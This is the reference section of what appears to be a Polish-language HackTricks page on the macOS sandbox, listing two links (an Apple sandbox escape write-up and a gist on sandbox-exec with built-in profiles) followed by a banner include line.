- [7] [Ucieczka z piaskownicy Apple przez uruchomienie pliku wykonywalnego](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza – sandbox-exec, ale dla wbudowanych profili](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
